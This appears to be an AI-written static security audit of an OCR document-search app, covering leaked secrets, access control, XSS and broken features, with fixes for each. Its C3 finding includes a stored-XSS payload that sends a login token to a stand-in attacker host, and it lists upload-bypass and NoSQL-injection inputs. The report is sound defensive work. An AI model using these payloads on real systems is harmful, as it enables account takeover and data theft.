# Security & Code Audit — OCR Document Search

**Date:** 2026-08-27
**Auditor:** Claude (static review)
**Scope:** Full audit — security, secrets, code quality, architecture, dependencies, repo hygiene
**Posture assumed:** Deployed or planning to deploy (findings weighted toward production risk)
**Changes made to your code:** None. This report is the only file added.

---

## Executive summary

The project has a sound overall shape — clean route/model/middleware/util separation, an async job queue with Socket.IO progress reporting, and a Mongo text index for search. The design instincts are good.

However, the audit found **6 critical** and **11 high-severity** issues. Two conclusions matter most:

**1. The application cannot currently work end-to-end.** There is no login endpoint on the server, but the client posts to `/api/auth/login`. Separately, passwords are hashed twice during registration, so password comparison could never succeed even if the route existed. Page thumbnails resolve to a doubled `/uploads/uploads/` path and 404. Pagination and the search filters are wired in the UI but do nothing on the server. This reads like a project where each feature was built and tested in isolation but never exercised as a whole.

**2. `server/.env` is committed to git and pushed to two GitHub remotes.** The secret currently in it is a placeholder, so nothing real has leaked yet — but the leak *mechanism* is live, and the placeholder is also being used as the real signing key.

Combined with a wide-open `/uploads` static mount, no per-user filtering on search, and a stored-XSS path into `dangerouslySetInnerHTML`, **this should not be exposed to the internet in its current state.**

| Severity | Count | Theme |
|---|---|---|
| Critical | 6 | Secret exposure, auth bypass, stored XSS, broken access control, known CVE |
| High | 11 | Core features non-functional |
| Medium | 19 | Production readiness, performance, input validation |
| Low | 21 | Repo hygiene, dead code, tooling, documentation |

### Fastest path to safe

1. Rotate `JWT_SECRET` to a real random value, remove `.env` from git tracking and history, add `.gitignore` files. (C1)
2. Delete both hardcoded `"your_jwt_secret"` fallbacks. (C2)
3. HTML-escape search output, or stop using `dangerouslySetInnerHTML`. (C3)
4. Add `uploader: req.user._id` to every document query; put auth in front of `/uploads`. (C4)
5. Upgrade `pdfjs-dist` to ≥ 4.2.67. (C5)
6. Then fix the auth flow (H1, H2) so the app actually runs.

---

## Critical

### C1 — `server/.env` is tracked in git and pushed to two remotes

`server/.env` appears in `.git/index`, meaning it is tracked and has been committed. `.git/config` shows two remotes:

- `origin` → `https://github.com/Dheeru-007/OCR_Document_Search.git`
- `college` → `https://github.com/unknown1958/OCR_Document_Search.git`

There is **no `.gitignore` at the project root and none in `server/`**. `client/.gitignore` covers `.env.local` and friends but *not* plain `.env`.

A likely source of false confidence: `server/nodemon.json` contains `"ignore": ["uploads/*", ".env"]`. That controls which file changes trigger a **nodemon restart** — it has no effect on git whatsoever.

The committed contents are:

```
PORT=5000
MONGO_URI=mongodb://localhost:27017/docsearch
JWT_SECRET=your_strong_jwt_secret_here
```

The mitigating factor is that `JWT_SECRET` is still the placeholder string, so no genuine secret has leaked. The aggravating factor is that this placeholder **is** the live signing key: anyone who reads either public repo can forge a valid JWT for any user ID and authenticate as them.

**Fix:** Generate a real secret (`node -e "console.log(require('crypto').randomBytes(64).toString('hex'))"`). Add a root `.gitignore` covering `.env`, `node_modules/`, and `uploads/`. Run `git rm --cached server/.env`, then purge it from history with `git filter-repo` (or BFG) and force-push both remotes. Commit a `server/.env.example` documenting the required keys with dummy values. If either repo is public, treat every value ever committed there as compromised.

### C2 — Hardcoded JWT fallback secret enables auth bypass

`server/middleware/auth.js:13-16`

```js
const decoded = jwt.verify(
  token,
  process.env.JWT_SECRET || "your_jwt_secret"
);
```

The same fallback appears in `server/controllers/authController.js:6`.

If `JWT_SECRET` is ever unset — a missing `.env` on a new host, a misconfigured container, a forgotten platform env var — the server silently accepts tokens signed with the public constant `"your_jwt_secret"`. There is no startup validation and no warning log. This fails open rather than closed, which is the wrong direction for an auth check.

There is also an inconsistency worth noting: `routes/auth.js:21` signs with bare `process.env.JWT_SECRET` (no fallback) while the middleware *verifies* with a fallback. So the two halves of the system disagree about what the secret is.

**Fix:** Delete both `|| "your_jwt_secret"` expressions. Validate required env vars at startup and refuse to boot without them:

```js
["JWT_SECRET", "MONGO_URI"].forEach((k) => {
  if (!process.env[k]) throw new Error(`Missing required env var: ${k}`);
});
```

### C3 — Stored XSS in search results, leading to account takeover

`server/routes/search.js:29-54` builds an HTML string from OCR text and the user's query:

```js
highlighted += `${before}<mark>${found}</mark>${after}... `;
```

`before`, `found`, and `after` are all raw substrings of OCR text. The fallback branch (line 50) is also raw: `text.substring(0, 100) + "..."`. The query *is* regex-escaped on line 32 — good instinct — but nothing is **HTML**-escaped.

The client then renders it directly. `client/src/App.js:610-612`:

```js
dangerouslySetInnerHTML={{
  __html: page.highlightedText,
}}
```

The attack: upload a document (or image) containing text like `<img src=x onerror="fetch('https://attacker/'+localStorage.token)">`. Tesseract OCRs it into `page.text`, it is stored in Mongo, and it executes in the browser of **anyone whose search matches that document**. Because search is not scoped per user (see C4), that is potentially every user of the system.

The payoff is full account takeover, because the JWT lives in `localStorage` and is therefore readable by injected script (`App.js:56`, `App.js:115`).

**Fix:** HTML-escape on the server before inserting `<mark>` tags — escape `before`/`found`/`after` individually, then wrap. Better, stop shipping HTML entirely: return `{ before, match, after }` as plain strings and let React render them as text nodes, which escapes automatically. Then remove `dangerouslySetInnerHTML`. Separately, move the JWT to an `httpOnly` cookie so XSS cannot read it, and add a Content-Security-Policy header.

### C4 — Broken access control: users can read and modify each other's documents

Three separate failures, all in the same direction.

**Search is not scoped to the requesting user.** `server/routes/search.js:18-27` queries only on text:

```js
const total = await Document.countDocuments({ $text: { $search: q } });
const results = await Document.find({ $text: { $search: q } }, ...)
```

`protect` populates `req.user` (line 4-5) but it is never used. The `Document` schema *does* have a `required` `uploader` field (`models/Document.js:21-25`) — it is set correctly on upload and then never filtered on. Any authenticated user can search the full OCR text of every document in the system.

**Re-OCR has no ownership check.** `server/routes/reocr.js:21-22`:

```js
const doc = await Document.findById(documentId);
if (!doc) return res.status(404).json({ error: "Document not found" });
```

No `uploader` comparison. The handler then overwrites `pages.$.text` — so this is not just an information leak, it is unauthorized **write** access to another user's data.

**`/uploads` is served with no authentication at all.** `server/server.js:26`:

```js
app.use("/uploads", express.static(path.join(__dirname, "uploads")));
```

This mount sits above the `protect` middleware, so the original uploaded PDFs and every rendered page PNG are readable by anonymous requests. Page filenames are predictable — `page_<documentId>_p<N>.png` — and `documentId` is returned to clients in search results and Socket.IO events, so guessing is not even required.

**Fix:** Add `uploader: req.user._id` to every `find`/`findById`/`countDocuments` call, and add an index on `uploader`. For files, stop serving the directory statically; add an authenticated route that verifies ownership before streaming:

```js
router.get("/file/:docId/:page", protect, async (req, res) => {
  const doc = await Document.findOne({ _id: req.params.docId, uploader: req.user._id });
  if (!doc) return res.sendStatus(404);
  // stream the file
});
```

### C5 — `pdfjs-dist` 3.4.120 has a known arbitrary-code-execution vulnerability

`server/package.json:25` declares `"pdfjs-dist": "^3.4.120"`; the installed version is confirmed as **3.4.120**.

This version is affected by **CVE-2024-4367**, a missing type check in PDF.js's font handling (`fontMatrix`) that allows a malicious PDF to execute arbitrary JavaScript in the context running PDF.js. It was fixed in PDF.js / `pdfjs-dist` **4.2.67**.

This matters more here than in a typical web app: `server/routes/upload.js:31` calls `pdfjs.getDocument({ data }).promise` on **untrusted, user-uploaded PDFs, inside the Node server process**. Code execution there is server-side, not browser-side — the blast radius includes your database credentials and filesystem.

> Note: I could not reach the network to re-confirm the advisory during this audit. Please verify with `npm audit` before acting, though the affected-version range is well established.

**Fix:** Upgrade to `pdfjs-dist@^4.2.67` or later. This is a major-version bump — the legacy build import path and worker setup in `upload.js:17-23` will likely need adjusting. Note that `server/pdf.worker.min.js` is a vendored copy of the worker and must be replaced to match the new version, or it will silently stay vulnerable. Run `npm audit` across `client/`, `server/`, and `test-ocr/`.

### C6 — Upload type filter is trivially bypassable, enabling stored XSS

`server/routes/upload.js:117-126` decides what to accept based on `file.mimetype`:

```js
if (
  file.mimetype === "application/pdf" ||
  file.mimetype.startsWith("image/")
) {
```

`mimetype` is taken from the `Content-Type` header of the multipart part — it is **supplied by the client** and never verified against file contents. The stored filename's extension comes from the client too (`upload.js:110`):

```js
const ext = path.extname(file.originalname).toLowerCase();
```

So a request declaring `Content-Type: image/png` with `filename="payload.html"` passes the filter and is written to disk as `<random>.html`. Because `/uploads` is a public static mount (C4), `express.static` then serves it back with `Content-Type: text/html` — stored XSS **on the API's own origin**, which is the worst place for it.

`image/svg+xml` also passes `startsWith("image/")`, giving the same result via SVG's embedded-script capability.

**Fix:** Validate the extension against an allowlist (`.pdf`, `.png`, `.jpg`, `.jpeg`) rather than trusting whatever arrives, and verify actual content with magic-byte sniffing (e.g. `file-type`) instead of the declared MIME type. Do not derive stored filenames from user input at all — generate the extension from the *detected* type. Serve uploads from a separate origin or with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff`.

---

## High — core functionality is broken

### H1 — There is no login endpoint

`server/routes/auth.js` mounts exactly one route: `router.post("/register", ...)` at line 9. A full sweep of the project found no `/login` path on any router. `server/server.js:35-38` mounts four routers, none of which provides one.

Meanwhile `client/src/App.js:109-112` posts to it, and `"login"` is the **default** `authMode` (`App.js:10`):

```js
const url =
  authMode === "login"
    ? "http://localhost:5000/api/auth/login"
    : "http://localhost:5000/api/auth/register";
```

Every login attempt returns 404. No existing user can get back in.

The working implementation already exists — `server/controllers/authController.js:35-53` has a correct `login` handler — but a project-wide search for `controllers` matched only that file's own header comment. **It is never imported by anything.** Someone appears to have refactored auth into a controller, then written a second inline version in the route file and left the controller orphaned.

**Fix:** Wire the controller up and delete the inline duplicate:

```js
const { register, login } = require("../controllers/authController");
router.post("/register", register);
router.post("/login", login);
```

This also resolves H2 and H3 in one move, since `authController.register` uses `User.create({ password })` (letting the pre-save hook hash once) and validates its inputs.

### H2 — Passwords are hashed twice, so login can never succeed

`server/routes/auth.js:17-19` hashes before saving:

```js
const hashedPassword = await bcrypt.hash(password, 10);
const newUser = new User({ name, email, password: hashedPassword });
await newUser.save();
```

But `server/models/User.js:16-20` also hashes on save:

```js
userSchema.pre("save", async function (next) {
  if (!this.isModified("password")) return next();
  this.password = await bcrypt.hash(this.password, 12);
```

On a new document `isModified("password")` is true, so the hook fires. The stored value is `bcrypt₁₂(bcrypt₁₀(plaintext))`. `comparePassword` (`User.js:23-25`) compares a raw candidate against that double hash, which can never match.

So even after fixing H1, every login would return "Invalid credentials". Any accounts already created through this route are **permanently unrecoverable** and will need a password reset or deletion.

**Fix:** Remove the manual `bcrypt.hash` from the route and pass the plaintext to the model — one hashing location only. The pre-save hook is the right place to keep it. Standardise on one cost factor (12 is fine).

### H3 — Registration crashes on missing fields

`server/routes/auth.js:11` destructures `{ name, email, password }` with no validation. `POST /api/auth/register` with an empty body reaches `bcrypt.hash(undefined, 10)`, which throws, and the catch block returns a misleading `500 Authentication failed`.

The dead `authController.register` (line 14-16) validates properly — another reason to adopt it.

There are also no password strength requirements anywhere, and no length limit (bcrypt silently truncates at 72 bytes).

### H4 — Uploaded document names are never saved

`server/routes/upload.js:137`:

```js
originalName: req.file.originalName,   // capital N
```

Multer sets `originalname`, all lowercase — confirmed in `server/node_modules/multer/lib/make-middleware.js:123-128`. The same file gets it *right* twice in the multer callbacks (`upload.js:106`, `upload.js:110`), so this is a single-character typo.

Result: `Document.originalName` is stored as `undefined`, `search.js:58` returns `undefined`, and `App.js:539` renders an empty heading where the filename should be. Users cannot tell their documents apart.

### H5 — All page thumbnails 404 (doubled `uploads/` path)

The `uploads/` prefix is included when the path is stored, then added again by the client.

Stored: `server/routes/upload.js:61-64` builds `path.join("uploads", "page_….png")`, and `server/utils/ocrUtils.js:40` persists it as-is with separators normalised:

```js
imageUrl: filePath.replace(/\\/g, "/"),   // → "uploads/page_….png"
```

Requested: `client/src/App.js:556`:

```js
src={`http://localhost:5000/uploads/${page.imageUrl}`}
```

That yields `http://localhost:5000/uploads/uploads/page_….png`, but the static mount (`server.js:26`) serves `/uploads/page_….png`. Every image is broken. The single-image (non-PDF) path has the same defect, since `req.file.path` also carries the prefix.

**Fix:** Store the bare filename in `imageUrl` and let the client (or, better, an authenticated file route per C4) supply the prefix.

### H6 — Re-OCR looks for images one directory too high

`server/routes/reocr.js:27`:

```js
const imagePath = path.join(__dirname, "..", "..", page.imageUrl);
```

`__dirname` is `server/routes`, so `../..` resolves to the **project root**, giving `<root>/uploads/page_….png`. The files are actually written relative to the server's working directory, i.e. `<root>/server/uploads/`. Re-OCR fails with ENOENT and returns `500 Re-OCR failed`.

There is a second, quieter bug in the same handler. `reocr.js:24` uses strict equality:

```js
const page = doc.pages.find((p) => p.pageNumber === pageNumber);
```

`pageNumber` comes from `req.body` (line 12). A JSON string `"1"` will never `===` the stored number `1`, so the route 404s. Coerce with `Number(pageNumber)`.

### H7 — First upload fails on a fresh clone

`server/uploads/` exists on this machine but is **empty**, and git does not track empty directories — so it does not exist for anyone cloning the repo. Nothing in the codebase creates it: a search for `mkdir` across all source files returned zero hits.

Multer would normally create the directory for you, but not as configured here. `server/node_modules/multer/storage/disk.js:20-25` calls `mkdirp.sync` **only when `destination` is a string**. `upload.js:101-103` passes a function:

```js
destination: (req, file, cb) => {
  cb(null, "uploads/");
},
```

so that branch is skipped. `fs.writeFile(pagePath, …)` at `upload.js:65` has the same problem.

Both paths are also **relative to the process working directory**, so they only land in `server/uploads` if the server happens to be started from inside `server/`. Launch it from the project root and files scatter to `<root>/uploads`.

**Fix:** Use an absolute path derived from `__dirname` and create it at startup:

```js
const UPLOAD_DIR = path.join(__dirname, "..", "uploads");
fs.mkdirSync(UPLOAD_DIR, { recursive: true });
```

Pass `UPLOAD_DIR` as a plain string to multer's `destination`.

### H8 — Pagination buttons do nothing

`client/src/App.js:628-631` and `653-658` only update state:

```js
onClick={() => setCurrentPage((prev) => Math.max(1, prev - 1))}
```

No `axios` call, and none of the three `useEffect` hooks in the file depends on `currentPage` (their dependency arrays are `[darkMode]`, `[]`, and `[user, jobId]`). Clicking Prev/Next changes the "Page X of Y" label and the disabled states while the displayed results never change.

There is a related stale-closure bug: `handleSearch` calls `setCurrentPage(1)` at line 166, then sends `page: currentPage` at line 174 — the pre-update value. So after paging to 3 and re-searching, the UI says page 1 while the request asks for page 3.

**Fix:** Extract the fetch into a `useCallback` and drive it from a `useEffect` keyed on `[currentPage, submittedQuery]`, rather than calling it directly from the submit handler.

### H9 — Search filters are decorative

`client/src/App.js:169-176` sends `type`, `startDate`, and `endDate`. `server/routes/search.js:10` reads only three keys:

```js
const { q = "", page = 1, limit = 10 } = req.query;
```

Nothing else touches `req.query`, and the Mongo filter is only `$text`. The three filter controls (`App.js:444-492`) have no effect.

`type` could not work as written even if it were read — `Document` has no `type` field (`models/Document.js:10-26`). Date filtering would work against `createdAt`.

### H10 — Every PDF is rendered twice

`server/routes/upload.js:48` and `:57`:

```js
const total = isPdf ? (await convertPdfToImages(filePath)).length : 1;
// ...
const pageBuffers = await convertPdfToImages(filePath);
```

`convertPdfToImages` rasterises **every page** at `scale: 2.0` into a canvas (`upload.js:34-41`). The first call's buffers are discarded after reading `.length`. This doubles CPU and peak memory for the most expensive operation in the system.

**Fix:** Call it once and use `pageBuffers.length`. To get the count cheaply without rendering, `pdf.numPages` is available straight from `getDocument`.

### H11 — 5-second upload timeout against a 25 MB limit

`client/src/App.js:147` sets `timeout: 5000` on the upload request, while the server accepts files up to 25 MB (`upload.js:116`). A 25 MB upload needs roughly 40 s on a 5 Mbps connection. Users on anything but a fast link will see "Upload failed" for uploads that are in fact succeeding server-side — leaving orphaned documents mid-processing.

**Fix:** Raise the timeout substantially (or drop it) and use axios's `onUploadProgress` to show real progress instead.

---

## Medium — production readiness, performance, validation

**M1 — Wide-open CORS.** `server/server.js:24` is bare `app.use(cors())`, which sends `Access-Control-Allow-Origin: *`. Any website can call your API with a token it has obtained. Restrict to an explicit origin allowlist from env.

**M2 — Socket.IO origin hardcoded.** `server.js:12-14` pins `origin: "http://localhost:3000"`. Real-time progress silently stops working the moment you deploy.

**M3 — API base URL hardcoded in the client.** `http://localhost:5000` appears in seven places (`App.js:67, 111, 112, 142, 168, 191, 556`). There is no `REACT_APP_API_URL`. This is a hard deployment blocker — extract to one config constant fed by an env var.

**M4 — Server boots even when MongoDB is unreachable.** `server.js:29-32` logs the connection error and continues; `server.listen` runs unconditionally. The service reports healthy while every request 500s. Either exit non-zero on connection failure or gate `listen` behind a successful connect.

**M5 — No security middleware.** No `helmet` (so no HSTS, `X-Content-Type-Options`, or CSP), no rate limiting on `/api/auth/*` (unlimited credential stuffing and account enumeration), no `limit` on `express.json()` (unbounded request bodies), and no account lockout. Add `helmet` and `express-rate-limit`.

**M6 — Job tracker grows without bound.** The in-memory `Map` at `server.js:17` is written on every job (`upload.js:49, 69, 85, 90`) and never pruned — a slow memory leak. It is also per-process, so job status vanishes on restart and breaks entirely behind more than one instance. Use a TTL cache for single-instance, or Redis/Mongo if you scale out.

**M7 — A Tesseract worker is spawned and destroyed per page.** `server/utils/ocrUtils.js:15` and `:18` create and terminate a worker on every call, and `upload.js:76` calls it in a per-page loop. Worker startup dominates runtime for multi-page PDFs. Initialise a pooled worker once at boot and reuse it.

**M8 — Worker leaked when OCR fails.** `ocrUtils.js:18` places `await worker.terminate()` inside the `try`, and the catch block (`51-54`) only logs and rethrows. Any throw from `recognize` — or from the Mongo updates on lines 22-43, also inside the same `try` — leaks the worker and its memory. Note `worker` is `const`-declared inside the `try`, so adding a `finally` requires hoisting the declaration first.

**M9 — The OCR language argument is silently ignored.** `ocrUtils.js:15-16` calls `createWorker()` with no language, then `worker.recognize(filePath, lang)`. In the installed tesseract.js **6.0.1**, the second parameter of `recognize` is an options object, not a language — `server/node_modules/tesseract.js/src/createWorker.js:168-170`:

```js
const recognize = async (image, opts = {}, output = { text: true }, jobId) => (
```

and the worker script discards non-objects outright (`worker-script/index.js:349-350` tests `typeof options === 'object'`). Language is set on the worker instead, via `createWorker(langs = 'eng', …)`. Net effect: OCR always runs in English, no error is raised, and the `language` parameter that `reocr.js:12` accepts from clients does nothing — yet it is still written to `pages.$.ocrLanguage` (`ocrUtils.js:28`), so **the database records a language that was not actually used**. Pass the language to `createWorker(lang)` instead.

**M10 — Socket.IO events are broadcast to every connected client.** `upload.js:68, 80, 86, 95` all use `io.emit`, not a room or per-socket emit. Every logged-in user receives every other user's job progress, completion events with `documentId`, and raw error messages. The client filters by `jobId` cosmetically (`App.js:71`), but the data has already crossed the wire. Authenticate sockets and emit to a per-user room.

**M11 — Pagination inputs are unvalidated.** `search.js:10` takes `page` and `limit` straight from the query string with no bounds. `?limit=1000000` enables bulk extraction and a memory-pressure DoS; a negative `page` produces a negative `skip`, which Mongo rejects. Clamp both (`Math.min(Math.max(1, +limit || 10), 100)`).

**M12 — No input validation layer, and a NoSQL injection surface.** No schema validation library is used anywhere. Because Express parses `?q[$ne]=x` into an object, `q.trim()` (`search.js:13`) throws a `TypeError`; `User.findOne({ email })` with `email={"$ne":null}` (`auth.js:12`) matches an arbitrary user and enables enumeration; `Document.findById(documentId)` with a non-string throws an unhandled `CastError`. Impact is currently limited to error-based probing and 500s, but the pattern is fragile. Validate and coerce every request input with `zod` or `express-validator`.

**M13 — Internal error messages are leaked to clients.** `upload.js:159` returns `"Upload failed: " + error.message`, and the same raw message goes out over Socket.IO (`upload.js:95`) to every connected client (M10). Multer and pdf.js messages include absolute filesystem paths. Log details server-side; return generic messages with a correlation ID.

**M14 — No global error handler.** `server.js` defines no `(err, req, res, next)` middleware. Multer rejections — wrong file type (`upload.js:124`) or exceeding 25 MB — fall through to Express's default handler and return an HTML error page to a client that expects JSON.

**M15 — Floating promise can crash the process.** `upload.js:156` calls `processDocumentJob(...)` without `await` or `.catch()`. Its internal catch block (lines 87-96) itself performs `await Document.findByIdAndUpdate(...)`; if that rejects — a plausible outcome when the DB is the reason the job failed — the rejection is unhandled, which terminates the process on Node 15+. Attach a terminal `.catch()`.

**M16 — Session lifecycle is incomplete.** Tokens last 7 days (`auth.js:22`) with no refresh mechanism and no server-side revocation, so logout is client-side only (`App.js:203-209`) and a stolen token stays valid for a week. There is also no axios response interceptor for 401, so an expired token leaves the UI in a broken logged-in state until the user manually clears storage.

**M17 — The `role` field is never enforced.** `User.js:10` defines `enum: ["user", "admin"]`, and `authController.login:44` returns it, but no route checks it. There is no `requireAdmin` middleware. Either implement authorization or drop the field so it does not imply protection that does not exist.

**M18 — Emails are not normalised.** `auth.js:12` looks up `email` verbatim. `unique: true` (`User.js:7`) enforces a case-sensitive index, so `User@x.com` and `user@x.com` become two accounts. Lowercase and trim on write (`lowercase: true, trim: true` in the schema).

**M19 — Uploaded files are never cleaned up.** The original PDF and every rendered page PNG stay on disk indefinitely; nothing deletes them when a document is removed or a job fails. Disk usage grows without bound, and failed jobs leave orphans. Delete the source file after successful OCR and add a cleanup path for failures.

---

## Low — hygiene, dead code, tooling

**L1 — `node_modules` is committed to git.** `.git/index` contains 408 `node_modules/` entries. This includes `canvas`'s prebuilt `.node` and `.dll` binaries, which are platform-specific and will not work on a Linux host. Beyond repo bloat and slow clones, committed dependencies mean `npm audit` and Dependabot cannot see what you are actually running. Add to `.gitignore` and `git rm -r --cached`.

**L2 — `eng.traineddata` committed twice.** Present in both `server/` and `test-ocr/` — a large binary duplicated in history. Download it at build time or fetch from a CDN.

**L3 — `.gitignore` coverage is inadequate.** None at the root or in `server/`; `client/.gitignore` misses plain `.env`. This is the root cause of C1, L1, and L2.

**L4 — No `.env.example`.** Nothing documents that `PORT`, `MONGO_URI`, and `JWT_SECRET` are required. A new contributor gets confusing runtime failures instead of a clear error.

**L5 — Substantial dead code.** Five scratch files in `server/` (`test-ocr-direct.js`, `test-ocr-download.js`, `test-ocr-local.js`, `test-ocr-manual.js`, `test-ocr-simple.js`), the whole `test-ocr/` directory with its own committed `node_modules`, the orphaned `server/controllers/authController.js` (H1), and `server/test.http`, which references a `./uploads/test.jpg` that does not exist. Delete these or move them under a clearly-marked `scratch/` directory that is gitignored.

**L6 — `craco.config.js` is dead configuration.** It `require`s `tailwindcss` and `autoprefixer` (lines 6-7), but `client/package.json:18-23` runs `react-scripts`, not `craco`, so the file is never loaded. `@craco/craco` is neither declared nor installed (zero matches in `client/package-lock.json`). `tailwindcss` (3.4.18) and `autoprefixer` *are* in `node_modules`, but only as transitive dependencies of `react-scripts` — undeclared phantom dependencies that could vanish on any upgrade. Nothing uses Tailwind regardless: no `@tailwind` directives in `client/src`, and no `tailwind.config.*` or `postcss.config.*`. Either commit to Tailwind properly (install and declare it, switch the scripts to craco) or delete the config file.

**L7 — `react-router-dom` is installed but never imported.** Declared at `client/package.json:13`; zero references in `client/src`. Consequently there is no routing at all — no shareable URLs, no browser history, and no route-level auth guards. All view switching is `useState`. Either adopt it or remove it.

**L8 — `path` is declared as a dependency.** `server/package.json:24` lists `"path": "^0.12.7"`, a deprecated userland shim that shadows the Node built-in and is years out of date. Remove it; `require("path")` resolves to the built-in.

**L9 — Test libraries are in `dependencies`.** `client/package.json:6-9` puts all four `@testing-library/*` packages in `dependencies`; there is no `devDependencies` block at all. This inflates production installs.

**L10 — `react-scripts` 5.0.1 (CRA) is unmaintained.** Create React App was formally deprecated in early 2025 and no longer receives security patches. Version 5.0.1 pulls known-vulnerable transitives (`nth-check` ReDoS via the svgo chain, `webpack-dev-server` 4.x, older `postcss`), most of which have no fix available without leaving CRA. Migrate to Vite — for an app this size it is a short job and also resolves L6.

**L11 — Two competing ESLint configs.** `client/package.json:24-29` sets `eslintConfig.extends: ["react-app", "react-app/jest"]` while `client/.eslintrc.js` extends `["eslint:recommended", "plugin:react/recommended"]` and **does not** extend `react-app`. The standalone file wins for CLI runs, which drops the `react-hooks` plugin — and `react-hooks/exhaustive-deps` is precisely the rule that would have flagged the stale-closure bug in H8. There is also no `lint` script. Consolidate on one config that includes `react-hooks`.

**L12 — The entire frontend is one 686-line component.** `App.js` holds auth, upload, search, filters, pagination, re-OCR, dark mode, and Socket.IO, with roughly 40 inline style objects duplicating what `App.css` already provides. Split into `AuthCard`, `UploadPanel`, `SearchPanel`, and `ResultCard`, and move styles into CSS.

**L13 — Duplicated UI text and an inaccessible link.** `App.js:297-299` renders "Don't have an account? Click SIGN UP" immediately followed by an `<a>` reading "Click SIGN UP" — visible duplication. The `<a onClick>` elements at lines 298 and 303 have no `href`, so they are not keyboard-focusable or screen-reader-announced as controls. Use `<button>`.

**L14 — The user's name is lost on reload.** `App.js:55-61` restores only `setUser({ token })`, so the greeting at line 314 always falls back to "User". The token is also never validated on load, so an expired one yields a logged-in UI whose every request 401s. Persist the user object, or verify the token against a `/api/auth/me` endpoint on mount.

**L15 — The socket reconnects on every job.** The effect at `App.js:64-97` lists `[user, jobId]` as dependencies, so setting or clearing `jobId` tears down and re-establishes the connection. Keep the socket in a `[user]`-scoped effect and read `jobId` from a ref.

**L16 — No meaningful tests, and the entry point is misdeclared.** `server/package.json:5` says `"main": "index.js"` but the entry is `server.js`; line 7's `test` script is still npm's failure stub. The only test file is CRA's default `client/src/App.test.js`, which asserts on boilerplate that no longer exists and therefore fails. Given the density of integration bugs in H1-H9, a handful of end-to-end tests over register → login → upload → search would have caught nearly all of them.

**L17 — Inconsistent timestamp conventions.** `User.js:12` uses `{ timestamps: true }`; `Document.js:20` hand-rolls `createdAt` and has no `updatedAt`. Use `timestamps: true` on both.

**L18 — Missing index on `Document.uploader`.** Only a text index exists (`Document.js:29`). Once tenancy filtering is added (C4), every query will filter on `uploader` — index it, ideally as a compound index alongside the text index.

**L19 — Dead variable.** `lastIndex` in `search.js` is assigned at line 45 and never read.

**L20 — No project documentation.** No README at the root; `client/README.md` is untouched CRA boilerplate. Nothing explains the two-package layout, prerequisites (MongoDB, native build tools for `canvas`), how to run either half, or the OCR pipeline's design.

**L21 — Committed editor settings without the matching tooling.** `.vscode/settings.json` enables `formatOnSave` with the Prettier extension, but there is no `.prettierrc` and Prettier is not a declared dependency. Contributors get divergent formatting depending on their local setup. Add Prettier as a dev dependency with a committed config.

---

## What the project does well

Worth stating plainly, because the finding count above is not the whole picture:

- **The architecture is sound.** Routes, models, middleware, and utils are cleanly separated, and the boundaries are in sensible places. Most of the fixes above are localised precisely because the structure is good.
- **The async job design is right.** Returning `202 Accepted` with a `jobId` (`upload.js:151-153`) rather than blocking on OCR is the correct approach for slow work, and pairing Socket.IO push with a `/api/job/:id/status` polling endpoint (`server.js:41-46`) is a thoughtful fallback for clients that miss events.
- **Security awareness is visible even where it is incomplete.** Regex metacharacters *are* escaped in `highlight()` (`search.js:32`); upload filenames *are* randomised rather than taken from user input (`upload.js:109-111`); a file size limit *is* set; bcrypt is used with a `pre("save")` hook and a `comparePassword` method, which is the textbook pattern. The gaps are omissions, not misunderstandings.
- **The data model fits the problem.** A Mongo text index with `textScore` sorting and `lean()` for read-only output (`search.js:20-27`) is the right tool. The `queued/processing/done/failed` state machine on `Document`, with failures actually recorded (`upload.js:89`), shows real thought about partial failure.
- **Surfacing per-page OCR confidence and offering Re-OCR below 80%** (`App.js:542`, `580-597`) is a genuinely good product instinct — it acknowledges that OCR is probabilistic and gives users a remedy instead of hiding it.

---

## Suggested remediation order

**Before any deployment (blocking):** C1 → C2 → C5 → C4 → C3 → C6.

Take secret rotation and history purging first (C1, C2), since everything else is moot while the signing key is public. Then the dependency upgrade (C5), because it is mechanical and the risk is server-side code execution. Then access control (C4) and the XSS pair (C3, C6), which are related — fixing the `/uploads` mount addresses part of both.

**To make the app functional:** H1 → H2 → H3 (one change to `routes/auth.js` largely covers all three), then H7 → H5 → H6 → H4 (the path and field-name fixes), then H8 → H9 → H10 → H11.

**Before real traffic:** M1-M5, M11-M15. These are the ones that turn a working app into a survivable one.

**Ongoing:** M6-M10 and M16-M19 for performance and correctness; the L-series for maintainability. L1-L4 are quick wins worth doing alongside C1, since they share a root cause.

One structural suggestion: after H1-H9 are resolved, add integration tests covering register → login → upload → search. Nearly every High finding is a seam bug — a mismatch between two components that each work alone. That is exactly the class of defect integration tests catch, and their absence (L16) is arguably the root cause behind this whole section.

---

## Method and limitations

**How this was done:** Static review of all first-party source in `client/src`, `server/`, and the project's configuration and manifest files, plus targeted inspection of installed package internals (`multer`, `tesseract.js`, `pdfjs-dist`) to confirm API contracts. Every finding above was checked against the actual file contents; each carries a file path and line number so you can verify it independently. A second reviewer pass re-validated the fifteen least-obvious claims, which corrected two of them (the Tailwind packages are transitively installed rather than absent, and `server/uploads/` exists locally though empty).

**What was not possible:**

- **No commands were run.** The Linux sandbox did not start during this session, so `npm audit`, `git status`, `git log`, and `npm outdated` could not be executed. Dependency findings are based on declared and installed versions read from `package.json`, `package-lock.json`, and `node_modules`, not on a live vulnerability scan. **Please run `npm audit` in `client/`, `server/`, and `test-ocr/`** — expect additional transitive findings, particularly under `react-scripts` (L10).
- **Git state was inferred, not queried.** The `.git/index` was searched directly to establish that `server/.env` and `node_modules` are tracked. This confirms they are staged/committed but says nothing about *which* commits or whether they were pushed. Confirm with `git log --all -- server/.env` and check both remotes before assuming the secret is or is not public.
- **No network access.** The CVE-2024-4367 advisory could not be re-verified live; that finding rests on the affected range (< 4.2.67) as documented in the public advisory. Confirm via `npm audit`.
- **Nothing was executed or tested at runtime.** Findings H1-H11 are derived from reading code paths end to end. They are high-confidence, but observed behaviour is always worth confirming.
- **`client/src/App.css`, `index.css`, and the CRA boilerplate files were not reviewed in depth**, as they carry negligible security or correctness risk.
